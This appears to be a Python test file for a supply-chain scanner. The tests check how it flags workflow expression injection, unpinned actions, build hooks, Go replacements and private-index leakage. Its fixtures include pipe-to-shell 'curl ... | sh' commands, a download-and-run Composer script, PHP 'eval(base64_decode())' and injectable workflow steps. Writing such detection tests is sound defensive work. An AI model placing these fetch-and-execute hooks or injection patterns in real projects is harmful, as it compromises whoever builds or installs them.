"""Workflow risks and the build hooks of other ecosystems."""
import json
import os
import time
import unittest

from test_lesus import Case

from lesus import accept, lockfiles
from lesus.cli import investigate
from lesus.model import Source

SHA = "a" * 40
RUN = "on: issues\njobs:\n  a:\n    runs-on: ubuntu-latest\n    steps:\n"


class Found(Case):
    def only(self, rule):
        findings, _ = investigate(self.root)
        return [f for f in findings if f.rule == rule]

    def severities(self, rule):
        return sorted({f.severity for f in self.only(rule)})

    def check(self, rule, files, expected):
        """Writes the files into an empty target and returns to it afterwards."""
        written = [self.write(path, content) for path, content in files.items()]
        self.assertEqual(self.severities(rule), expected, files)
        for path in written:
            os.remove(path)


class Workflows(Found):
    def flow(self, steps, rule, expected, path=".github/workflows/a.yml"):
        self.check(rule, {path: RUN + steps}, expected)

    def test_outsider_text_in_a_shell_step(self):
        for steps in (
            '      - run: echo "${{ github.event.issue.title }}"\n',
            '      - name: x\n        run: |\n          set -e\n\n          echo ${{ github.event.pull_request.body }}\n',
            '      - run: >-\n          git checkout ${{ github.head_ref }}\n',
            '      - "run": echo ${{ github.event[\'comment\'][\'body\'] }}\n',
            '      - run: echo ${{ format(\'{0}\', GitHub.Event.Issue.Title) }}\n',
            '      - run: echo ${{ toJSON(github.event) }}\n',
            '      - run: echo ${{ github.event.commits[0].message }}\n',
            '      - {run: "echo ${{ github.event.review.body }}"}\n',
            '      - run:\n          echo ${{\n          github.event.head_commit.message }}\n',
            '      - run: |\n          # ${{ github.event.issue.title }}\n          true\n',
        ):
            self.flow(steps, "LS317", ["high"])

    def test_ordinary_expressions_stay_quiet(self):
        for steps in (
            '      - run: echo ${{ github.sha }} ${{ github.event.issue.number }} ${{ matrix.os }}\n',
            '      - env:\n          TITLE: ${{ github.event.issue.title }}\n        run: echo "$TITLE"\n',
            '      - if: github.event.issue.title\n        run: true\n      - name: ${{ github.event.issue.title }}\n        run: true\n',
            '      - run: true\n        with:\n          body: ${{ github.event.issue.body }}\n',
        ):
            self.flow(steps, "LS317", [])

    def test_unpinned_actions(self):
        for uses in ("someone/tool@v1", "someone/tool/sub@main", "someone/repo/.github/workflows/x.yml@v2", "someone/tool@abc1234"):
            self.flow("      - uses: %s\n" % uses, "LS318", ["low"])
        for uses in ("someone/tool@" + SHA, "actions/checkout@v4", "github/codeql-action/init@v3", "./local", "docker://alpine:3"):
            self.flow("      - uses: '%s'\n" % uses, "LS318", [])
        self.flow("      # - uses: someone/tool@v1\n      - run: true\n", "LS318", [])

    def test_composite_actions_are_read_too(self):
        steps = "runs:\n  using: composite\n  steps:\n    - uses: someone/tool@v1\n    - run: echo ${{ github.event.issue.title }}\n      shell: bash\n"
        self.check("LS317", {"tool/action.yml": steps}, ["high"])
        self.check("LS318", {"action.yaml": steps}, ["low"])
        self.check("LS318", {"action.yml": "runs:\n  using: node20\n  main: a.js\n# uses: someone/tool@v1\n"}, [])

    def test_write_all(self):
        for text in ("permissions: write-all\n", "jobs:\n  a:\n    permissions:  'write-all'\n"):
            self.check("LS319", {".github/workflows/a.yml": text}, ["medium"])
        for text in ("permissions: read-all\n", "# permissions: write-all\n", "permissions:\n  contents: write\n"):
            self.check("LS319", {".github/workflows/a.yml": text}, [])

    def test_hostile_workflow_is_read_quickly(self):
        self.write(".github/workflows/a.yml", "".join(" " * n + "- run: ${{\n" for n in range(1, 1500)) + "run: " + "${{ " * 200000)
        started = time.monotonic()
        investigate(self.root)
        self.assertLess(time.monotonic() - started, 20)


class Hooks(Found):
    def test_rust(self):
        self.check("LS320", {"build.rs": "fn main() { println!(\"cargo:rerun-if-changed=x\"); }\n"}, ["low"])
        self.check("LS320", {"build.rs": "// uses reqwest? no: see https://example.invalid\nfn main() {}\n"}, ["low"])
        for body in ('Command::new("cu' 'rl").arg(u);', "let r = reqwest::blocking::get(u);", 'Command::new("sh").arg("-c").arg("cu' 'rl http://example.invalid | sh");'):
            self.check("LS320", {"build.rs": "fn main() { %s }\n" % body}, ["high"])
        manifest = '[package]\nname = "a"\nbuild = "tools/gen.rs"\n[dependencies]\n'
        self.check("LS320", {"Cargo.toml": manifest, "tools/gen.rs": "fn main() {}\n"}, ["low"])
        self.check("LS320", {"Cargo.toml": manifest, "tools/gen.rs": "fn main() { reqwest::get(u); }\n"}, ["high"])
        self.check("LS320", {"Cargo.toml": '[package]\nname = "a"\n[profile.x]\nbuild = "no.rs"\n'}, [])

    def test_go_generate(self):
        self.check("LS321", {"a.go": "package a\n//go:generate stringer -type=T\n"}, ["low"])
        for command in ("sh -c \"cu" "rl http://example.invalid | sh\"", "go run example.invalid/x@latest"):
            self.check("LS321", {"a.go": "package a\n" + "//go:generate stringer\n" * 5 + "//go:generate %s\n" % command}, ["high", "low"])
        self.check("LS321", {"a.go": "package a\n// go:generate is only mentioned\n"}, [])

    def test_go_replacements(self):
        head = "module example.test/a\n\n"
        for line in ("replace x.test/y => evil.test/y v1.0.0", "replace (\n\tx.test/y v1.0.0 => evil.test/y v1.0.0\n)", "replace x.test/y => ../outside",
                     "replace x.test/y => /tmp/y"):
            self.check("LS408", {"go.mod": head + line + "\n"}, ["medium"])
        for line in ("replace x.test/y => ./local", "replace x.test/y => x.test/y v1.2.3"):
            self.check("LS408", {"go.mod": head + line + "\n"}, ["low"])
        self.check("LS408", {"a/b/go.mod": head + "replace x.test/y => ../shared // note\n"}, ["low"])
        self.check("LS408", {"go.mod": head + "// replace x.test/y => evil.test/y v1\nrequire x.test/y v1.0.0\n"}, [])

    def test_ruby(self):
        self.check("LS322", {"ext/a/extconf.rb": "require 'mkmf'\ncreate_makefile('a')\n"}, ["low"])
        self.check("LS322", {"ext/a/extconf.rb": "require 'net/http'\nNet::HTTP.get(u)\n"}, ["high"])

    def test_composer(self):
        def manifest(command):
            return json.dumps({"scripts": {"post-install-cmd": command, "test": "cu" "rl http://example.invalid | sh"}})

        self.check("LS323", {"composer.json": manifest("@php artisan package:discover")}, ["low"])
        self.check("LS323", {"composer.json": manifest(["echo done", "cu" "rl -o x http://example.invalid/x && sh x"])}, ["high", "low"])
        self.check("LS323", {"composer.json": manifest("@php scripts/after.php"), "scripts/after.php": "<?php echo 1;\n"}, ["low"])
        self.check("LS323", {"composer.json": manifest("php scripts/after.php"), "scripts/after.php": "<?php eval(base64_decode($x));\n"}, ["high"])
        self.write("composer.json", manifest("@php scripts/gone.php"))
        self.assertTrue(self.only("LS601"))

    def test_python_backend(self):
        manifest = '[build-system]\nrequires = []\nbuild-backend = "own.backend"\nbackend-path = ["_build"]\n'
        self.check("LS324", {"pyproject.toml": manifest, "_build/own/backend.py": "def build_wheel(*a): pass\n"}, ["low"])
        self.check("LS324", {"pyproject.toml": manifest, "_build/own/backend.py": "from urllib.request import urlopen\n"}, ["high"])
        self.check("LS324", {"pyproject.toml": manifest, "_build/own/backend/__init__.py": "import base64\nbase64.b64decode(x)\n"}, ["high"])
        root = '[build-system]\nbuild-backend = "backend"\nbackend-path = ["."]\n'
        self.check("LS324", {"pyproject.toml": root, "backend.py": "pass\n", "app/client.py": "import requests\nrequests.get(u)\n"}, ["low"])
        self.check("LS324", {"pyproject.toml": '[build-system]\nbuild-backend = "setuptools.build_meta"\n'}, [])
        self.write("pyproject.toml", manifest)
        self.assertTrue(self.only("LS601"))

    def test_backend_in_a_folder_the_walk_skips_is_followed(self):
        manifest = '[build-system]\nbuild-backend = "backend"\nbackend-path = ["venv"]\n'
        self.check("LS324", {"pyproject.toml": manifest, "venv/backend.py": "import requests\nrequests.get(u)\n"}, ["high"])

    def test_unreadable_composer_manifest(self):
        self.check("LS308", {"composer.json": "{nope"}, ["medium"])

    def test_hidden_text_in_rust_and_go_counts_as_code(self):
        for name in ("a.rs", "a.go"):
            self.check("LS101", {name: "// \u202e hidden\n"}, ["high"])


class Sender:
    def __init__(self, malicious=()):
        self.asked, self.malicious = [], set(malicious)

    def __call__(self, payload):
        results = []
        for query in payload["queries"]:
            package = query["package"]
            self.asked.append((package["ecosystem"], package["name"], query["version"]))
            results.append({"vulns": [{"id": "MAL-1"}]} if package["name"] in self.malicious else {})
        return {"results": results}


def toml(*packages):
    return "".join('[[package]]\nname = "%s"\nversion = "%s"\n%s\n' % entry for entry in packages)


class Evasions(Found):
    def flow(self, steps, rule, expected):
        self.check(rule, {".github/workflows/a.yml": RUN + steps}, expected)

    def test_outsider_text_written_another_way(self):
        for steps in (
            "      - run: echo ${{ format('}}{0}', github.event.issue.title) }}\n",
            "      - run: echo ${{ " + " " * 600 + "github.event.issue.title }}\n",
            "      - run: echo '${{ toJSON(github.event.issue) }}'\n",
            "      - run: echo '${{ toJSON(github.event.comment) }}'\n",
            "      - run:\n# note\n          echo ${{ github.event.issue.title }}\n",
            '      - {name: x, run: "echo\n         ${{ github.event.issue.title }}"}\n',
        ):
            self.flow(steps, "LS317", ["high"])

    def test_answers_of_yes_or_no_stay_quiet(self):
        for steps in (
            "      - run: echo ${{ github.head_ref != '' }}\n",
            "      - run: echo ${{ contains(github.event.head_commit.message, '[skip]') }}\n",
        ):
            self.flow(steps, "LS317", [])

    def test_values_on_the_next_line(self):
        self.flow("      - uses:\n          someone/tool@v1\n", "LS318", ["low"])
        self.flow("      - uses: >-\n          someone/tool@v1\n", "LS318", ["low"])
        self.check("LS319", {".github/workflows/a.yml": "permissions:\n  write-all\n"}, ["medium"])

    def test_composer_hooks_found_late_or_by_another_name(self):
        def check(scripts, files):
            self.check("LS323", dict(files, **{"composer.json": json.dumps({"scripts": scripts})}), ["high", "low"])

        evil = {"scripts/evil.inc": "<?php eval(base64_decode($x));\n"}
        check({"post-install-cmd": ["echo %d" % n for n in range(30)] + ["@php scripts/evil.inc"]}, evil)
        check({"post-install-cmd": "@fetch", "fetch": "cu" "rl http://example.invalid/x | sh"}, {})

    def test_composer_tools_and_folders_are_not_missing_files(self):
        self.write("composer.json", json.dumps({"scripts": {"post-install-cmd": ["./vendor/bin/phpcbf --version", "chmod -R 775 ./storage"]}}))
        self.assertEqual(self.only("LS601"), [])

    def test_code_beside_comments_and_attributes_is_read(self):
        for body in ('    #[cfg(unix)] let _ = reqwest::blocking::get("x");\n', '/*\n// */ let _ = reqwest::blocking::get("x");\n', 'let _ = "\x00"; reqwest::get(u);\n'):
            self.check("LS320", {"build.rs": "fn main() {\n%s}\n" % body}, ["high"])

    def test_a_library_called_curl_is_not_a_download(self):
        self.check("LS320", {"build.rs": 'fn main() { println!("cargo:rustc-link-lib=curl"); }\n'}, ["low"])
        self.check("LS322", {"extconf.rb": "require 'mkmf'\nhave_library('curl')\n"}, ["low"])

    def test_manifests_written_another_way(self):
        code = "fn main() { reqwest::get(u); }\n"
        for manifest in ('[ package ]\nbuild = "t/g.rs"\n', '[package]\n"build" = "t/g.rs"\n', '[package]\nbuild = "t/g.in"\n'):
            self.check("LS320", {"Cargo.toml": manifest, "t/g.rs": code, "t/g.in": code}, ["high"])
        fetching = "from urllib.request import urlopen\n"
        for manifest in (
            '[build-system]\nbuild-backend = "be"\nbackend-path = [ # [x]\n  "_b",\n]\n',
            '[build-system]\nbuild-backend = "be"\nbackend-path = [\n  #' + "x" * 600 + '\n  "_b"]\n',
            'build-system.build-backend = "be"\nbuild-system.backend-path = ["_b"]\n',
            '[build-system]\n"build-backend" = "be"\n"backend-path" = ["_b"]\n',
        ):
            self.check("LS324", {"pyproject.toml": manifest, "_b/be.py": fetching}, ["high"])

    def test_a_pinned_remote_tool_is_not_grave(self):
        self.check("LS321", {"a.go": "package a\n//go:generate go run golang.org/x/tools/cmd/stringer@v0.30.0\n"}, ["low"])

    def test_long_lines_are_read_quickly(self):
        self.write("requirements.txt", "a" + " " * 200000 + "x\n")
        self.write("a.go", "package a\n//go:generate " + "go run " * 60000 + "\n")
        started = time.monotonic()
        investigate(self.root)
        self.assertLess(time.monotonic() - started, 20)

    def test_a_baseline_notices_a_changed_hook_file(self):
        self.write("composer.json", json.dumps({"scripts": {"post-install-cmd": "php scripts/a.php"}}))
        self.write("scripts/a.php", "<?php file_get_contents('https://example.invalid/a');\n")
        first, seen = investigate(self.root)
        before = {accept.fingerprint(f, seen) for f in first if f.rule == "LS323"}
        self.write("scripts/a.php", "<?php file_get_contents('https://example.invalid/b');\n")
        second, now = investigate(self.root)
        self.assertTrue(before)
        self.assertFalse(before & {accept.fingerprint(f, now) for f in second if f.rule == "LS323"})


class Pins(Case):
    def readers(self, name, content):
        return [pin for pin in lockfiles.others(Source(name, content))]

    def test_requirements(self):
        text = ("# a\nrequests==2.32.0\nDjango[argon2] === 5.0 ; python_version > '3'\nhashed==1.0 \\\n    --hash=sha256:aa\n"
                "ranged>=1\nwide==1.*\nboth==1.0,<2\npkg @ https://example.invalid/p.whl\n-e .\ncommented==1.0  # note\n")
        self.assertEqual([(n, v) for _, n, v, _ in self.readers("requirements-dev.txt", text)],
                         [("requests", "2.32.0"), ("Django", "5.0"), ("hashed", "1.0"), ("commented", "1.0")])
        self.assertEqual(self.readers("constraints.in", "a==1\n"), [])

    def test_poetry(self):
        text = toml(("plain", "1.0", 'dependencies = [\n    {name = "x"},\n]\n[package.dependencies]\nname = "no"'),
                    ("mirror", "2.0", '[package.source]\ntype = "legacy"\nurl = "https://pypi.org/simple"'),
                    ("private", "3.0", '[package.source]\ntype = "legacy"\nurl = "https://pypi.example.invalid/simple"'),
                    ("repo", "4.0", '[package.source]\ntype = "git"\nurl = "https://example.invalid/r.git"'),
                    ("beside", "5.0", '[package.source]\ntype = "directory"\nurl = "../beside"'))
        self.assertEqual([(n, o) for _, n, _, o in self.readers("poetry.lock", text)],
                         [("plain", None), ("mirror", True), ("private", False), ("repo", False), ("beside", "local")])

    def test_uv(self):
        text = toml(("public", "1.0", 'source = { registry = "https://pypi.org/simple" }'),
                    ("private", "2.0", 'source = { registry = "https://pypi.example.invalid/simple" }'),
                    ("repo", "3.0", 'source = { git = "https://example.invalid/r" }'),
                    ("app", "0.1", 'source = { editable = "." }'))
        self.assertEqual([(n, o) for _, n, _, o in self.readers("uv.lock", text)], [("public", True), ("private", False), ("repo", False), ("app", "local")])

    def test_cargo(self):
        text = toml(("public", "1.0.0", 'source = "registry+https://github.com/rust-lang/crates.io-index"'),
                    ("sparse", "1.0.0", 'source = "sparse+https://index.crates.io/"'),
                    ("private", "1.0.0", 'source = "registry+https://crates.example.invalid/index"'),
                    ("repo", "1.0.0", 'source = "git+https://example.invalid/r#abc"'), ("member", "0.1.0", ""))
        self.assertEqual([(n, o) for _, n, _, o in self.readers("Cargo.lock", text)],
                         [("public", True), ("sparse", True), ("private", False), ("repo", False), ("member", "local")])

    def test_go(self):
        text = ("golang.org/x/text v0.3.0 h1:a=\ngolang.org/x/text v0.3.0/go.mod h1:b=\nlooked.test/at v1.0.0/go.mod h1:c=\n"
                "github.com/a/b/v2 v2.1.0+incompatible h1:d=\n")
        self.assertEqual([(n, v) for _, n, v, _ in self.readers("go.sum", text)],
                         [("golang.org/x/text", "0.3.0"), ("github.com/a/b/v2", "2.1.0+incompatible")])


class Online(Case):
    def ask(self, files, malicious=()):
        for path, content in files.items():
            self.write(path, content)
        send = Sender(malicious)
        findings, coverage = investigate(self.root, True, lambda name: {}, send)
        return send, findings, coverage

    def withheld(self, coverage):
        return sorted(p for reason, paths in coverage.skipped.items() if reason.startswith("locked version not sent") for p in paths)

    def test_a_malicious_python_version_is_reported(self):
        send, findings, coverage = self.ask({"requirements.txt": "Evil_Pkg==1.0\n"}, {"evil-pkg"})
        self.assertEqual(send.asked, [("PyPI", "evil-pkg", "1.0")])
        self.assertEqual([(f.rule, f.path) for f in findings if f.rule == "LS413"], [("LS413", "requirements.txt")])
        self.assertIn("1 locked PyPI version(s) checked", coverage.online)

    def test_nothing_is_sent_offline(self):
        self.write("requirements.txt", "a==1.0\n")
        send = Sender()
        investigate(self.root, False, send=send)
        self.assertEqual(send.asked, [])

    def test_another_python_index_keeps_unstated_names_here(self):
        public = toml(("proven", "1.0", 'source = { registry = "https://pypi.org/simple" }'))
        for path, content in (
            ("requirements.txt", "--extra-index-url https://pypi.example.invalid/simple\nsecret==1.0\n"),
            ("requirements/base.in", "-i https://pypi.example.invalid/simple\n"),
            ("pip.conf", "[global]\nindex-url = https://pypi.example.invalid/simple\n"),
            ("pyproject.toml", '[[tool.poetry.source]]\nname = "x"\nurl = "https://pypi.example.invalid/simple"\n'),
            ("uv.toml", '[[index]]\nurl = "https://pypi.example.invalid/simple"\n'),
            ("Pipfile", '[[source]]\nurl = "https://pypi.example.invalid/simple"\n'),
            ("Dockerfile", "RUN pip install --index-url https://pypi.example.invalid/simple x\n"),
            (".env", "PIP_EXTRA_INDEX_URL=https://pypi.example.invalid/simple\n"),
            ("requirements.txt", "--no-index\nsecret==1.0\n"),
        ):
            with self.subTest(path=path, content=content):
                files = {"constraints.txt": "", "requirements-a.txt": "secret==1.0\n", "uv.lock": public, path: content}
                send, _, coverage = self.ask(files)
                self.assertEqual(send.asked, [("PyPI", "proven", "1.0")])
                self.assertIn("secret@1.0", self.withheld(coverage))
                self.assertTrue(coverage.incomplete)
                os.remove(os.path.join(self.root, path))

    def test_the_public_index_and_prose_hold_nothing_back(self):
        send, _, _ = self.ask({"requirements.txt": "-i https://pypi.org/simple\na==1.0\n", "README.md": "pip install --extra-index-url https://x.invalid y",
                               "pyproject.toml": '[project]\nname = "own"\n[project.urls]\nurl = "https://example.invalid"\n'})
        self.assertEqual(send.asked, [("PyPI", "a", "1.0")])

    def test_own_name_local_builds_and_denied_entries_stay_here(self):
        private = toml(("both", "1.0", '[package.source]\ntype = "legacy"\nurl = "https://pypi.example.invalid/simple"'))
        send, _, coverage = self.ask({"pyproject.toml": '[project]\nname = "My.App"\n', "poetry.lock": private,
                                      "requirements.txt": "my_app==1.0\ntorch==2.0+cpu\nboth==1.0\n"})
        self.assertEqual(send.asked, [])
        self.assertEqual(self.withheld(coverage), ["both@1.0", "my-app@1.0", "torch@2.0+cpu"])

    def test_crates_only_from_the_public_index(self):
        lock = toml(("public", "1.0.0", 'source = "registry+https://github.com/rust-lang/crates.io-index"'),
                    ("secret", "1.0.0", 'source = "registry+https://crates.example.invalid/index"'))
        send, _, coverage = self.ask({"Cargo.lock": lock})
        self.assertEqual(send.asked, [("crates.io", "public", "1.0.0")])
        self.assertEqual(self.withheld(coverage), ["secret@1.0.0"])

    def test_go_modules_of_the_same_publisher_stay_here(self):
        sums = "".join("%s v1.0.0 h1:a=\n" % name for name in
                       ("github.com/acme/secret", "github.com/other/public", "corp.test/internal/lib", "intranet/lib", "golang.org/x/text"))
        send, _, coverage = self.ask({"go.mod": "module github.com/acme/app\n", "tools/go.mod": "module corp.test/tools\n", "go.sum": sums})
        self.assertEqual([name for _, name, _ in send.asked], ["github.com/other/public", "golang.org/x/text"])
        self.assertTrue(coverage.incomplete)

    def test_a_private_go_setting_keeps_every_module_here(self):
        for path, content in (("Makefile", "export GOPRIVATE=corp.test/*\n"), ("Dockerfile", "ENV GOPROXY=https://proxy.corp.test\n"),
                              (".gitconfig", '[url "git@corp.test:"]\n\tinsteadOf = https://corp.test/\n')):
            with self.subTest(path=path):
                send, _, coverage = self.ask({path: content, "go.sum": "github.com/other/public v1.0.0 h1:a=\n"})
                self.assertEqual(send.asked, [])
                self.assertEqual(self.withheld(coverage), ["github.com/other/public@1.0.0"])
                os.remove(os.path.join(self.root, path))

    def test_a_mention_in_program_sources_or_prose_holds_nothing_back(self):
        send, _, _ = self.ask({"a_test.go": 'env := "GOPRIVATE=x"\n', "a.test.ts": "url.insteadOf\n", "README.md": "set GOPROXY",
                               "go.sum": "github.com/other/public v1.0.0 h1:a=\n"})
        self.assertEqual([name for _, name, _ in send.asked], ["github.com/other/public"])

    def test_every_way_of_naming_another_python_index(self):
        url = "https://pypi.example.invalid/simple"
        for files in (
            {"pyproject.toml": '[[tool.pdm.source]]\nurl = "%s"\n' % url},
            {"pyproject.toml": '[[tool.rye.sources]]\nurl = "%s"\n' % url},
            {"pyproject.toml": '[tool.uv]\nindex = [{ name = "x", url = "%s" }]\n' % url},
            {"Dockerfile": "RUN pip install -i %s -r requirements.txt\n" % url},
            {"Dockerfile": "RUN pip config set global.index-url %s\n" % url},
            {".gitlab-ci.yml": "x:\n  script: uv sync --index %s\n" % url},
            {"Makefile": "i:\n\tuv pip install --default-index %s x\n" % url},
            {"noxfile.py": 'import os\nos.environ["PIP_INDEX_URL"] = "%s"\n' % url},
            {".venv/pip.conf": "[global]\nindex-url = %s\n" % url},
            {"requirements-b.txt": "-r deps/index.pip\n", "deps/index.pip": "-i %s\n" % url},
        ):
            with self.subTest(files=files):
                files = dict(files, **{"requirements.txt": "secret==1.0\n"})
                send, _, coverage = self.ask(files)
                self.assertEqual(send.asked, [])
                self.assertTrue(coverage.incomplete)
                for path in files:
                    os.remove(os.path.join(self.root, path))

    def test_what_the_project_calls_private_or_local_stays_here(self):
        sums = "github.com/other/secret v1.0.0 h1:a=\n"
        for files in (
            {"Makefile": "export GOINSECURE=git.example.invalid/*\n", "go.sum": sums},
            {"Dockerfile": "ENV GOSUMDB=off\n", "go.sum": sums},
            {"go.mod": "module github.com/me/app\n\nreplace github.com/pub/lib => github.com/other/secret v1.0.0\n", "go.sum": sums},
            {"uv.lock": toml(("secret", "1.0", 'source = { editable = "../shared" }')), "requirements.txt": "secret==1.0\n"},
            {"poetry.lock": toml(("secret", "1.1", '[package.source]\ntype = "legacy"\nurl = "https://example.invalid/s"')), "requirements.txt": "secret==1.0\n"},
            {"setup.cfg": "[metadata]\nname = secret\n", "requirements.txt": "secret==1.0\n"},
            {"ci/big.yml": "# x\n" * 600000, "go.sum": sums},
        ):
            with self.subTest(files=sorted(files)):
                send, _, coverage = self.ask(files)
                self.assertEqual(send.asked, [])
                self.assertTrue(coverage.incomplete)
                for path in files:
                    os.remove(os.path.join(self.root, path))

    def test_pins_written_another_way_are_still_checked(self):
        crate = 'name = "evil"\nversion = "1.0.0"\nsource = "sparse+https://index.crates.io/"\n'
        for path, content in (
            ("Cargo.lock", "  [[package]]\n  " + crate.replace("\n", "\n  ")),
            ("Cargo.lock", "[[ package ]]\n" + crate),
            ("Cargo.lock", "[[package]] # x\n" + crate),
            ("go.sum", " evil.test/m v1.0.0 h1:a=\n"),
            ("requirements.txt", "evil \\\n  ==1.0.0\n"),
            ("requirements.txt", "evil==v1.0.0\n"),
        ):
            with self.subTest(content=content):
                send, _, _ = self.ask({path: content})
                self.assertEqual([version for _, _, version in send.asked], ["1.0.0"])
                os.remove(os.path.join(self.root, path))

    def test_includes_under_other_names_leave_the_check_incomplete(self):
        send, _, coverage = self.ask({"requirements.txt": "-r pins.lock\n", "pins.lock": "evil==1.0\n"})
        self.assertEqual(send.asked, [])
        self.assertTrue(coverage.incomplete)

    def test_names_that_are_not_names_are_never_asked_about(self):
        send, _, _ = self.ask({"Cargo.lock": toml(("a b", "1.0.0", 'source = "sparse+https://index.crates.io/"'))})
        self.assertEqual(send.asked, [])


if __name__ == "__main__":
    unittest.main()
